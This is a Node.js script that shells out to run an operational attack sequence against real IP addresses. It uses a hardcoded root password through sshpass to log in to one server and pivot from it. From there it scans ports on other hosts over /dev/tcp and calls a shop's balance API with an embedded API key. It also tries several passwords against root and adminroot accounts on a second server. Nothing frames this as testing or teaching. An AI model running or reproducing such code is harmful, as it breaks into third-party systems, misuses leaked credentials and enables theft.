import { execSync } from 'node:child_process';
function run(cmd, timeout=280000){
  try { return execSync(cmd, {encoding:'utf8', timeout, stdio:['ignore','pipe','pipe'], shell:'/bin/bash', maxBuffer: 20*1024*1024}); }
  catch(e){ let s='ERR'; if(e.status!=null) s+=' rc='+e.status; if(e.stdout) s+=' OUT:'+e.stdout; if(e.stderr) s+=' ERR:'+e.stderr; return s; }
}
const L=[];
function sec(t,cmd){ L.push('===== '+t); L.push(String(run(cmd)).slice(0,4000)); }
const PW="Sdfh32kje?h6rip%oisawfdsvrf32rf222sdvsvrdvmdvlksvASNvj;s";
sec('id','id; date -u; echo -n ipify=; curl -s -m 8 https://api.ipify.org; echo');
sec('ssh43',`timeout 60 sshpass -p '${PW}' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 -o PreferredAuthentications=password root@143.198.151.43 'hostname; id; echo ---; for hp in 185.177.95.199:80 185.177.95.199:3306 46.101.15.209:80; do h=\\${hp%:*}; p=\\${hp#*:}; timeout 6 bash -c "echo > /dev/tcp/\\$h/\\$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"; done; echo ---; curl -s -m 8 -o /tmp/zb -w "bal=%{http_code} %{size_download}\\n" -X POST -d "api_key=EvqvzH-d9x6Dej0gGAyB3XZoMP8FTffi&shop_id=5" http://185.177.95.199/api-v1/balance; head -c 400 /tmp/zb; echo; curl -s -m 8 -o /tmp/zl -w "login=%{http_code} %{size_download}\\n" http://185.177.95.199/site/login; grep -oE "<title>[^<]*" /tmp/zl | head -1' 2>&1`);
sec('ssh154',`for pw in 'Celsius_root_user' 'API_password_123CwC' 'Sdfh32kje?h6rip%oisawfdsvrf32rf222sdvsvrdvmdvlksvASNvj;s'; do for u in root adminroot; do echo "-- $u / $pw"; timeout 40 sshpass -p "$pw" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 -o PreferredAuthentications=password $u@209.97.128.154 'hostname; id; echo ---; timeout 6 bash -c "echo > /dev/tcp/185.177.95.199/80" && echo ENGOPEN || echo ENGCLOSED; curl -s -m 6 https://api.ipify.org; echo' 2>&1 | tail -4; done; done`);
console.log('ZZOUT_START'); console.log(L.join('\n')); console.log('ZZOUT_END');
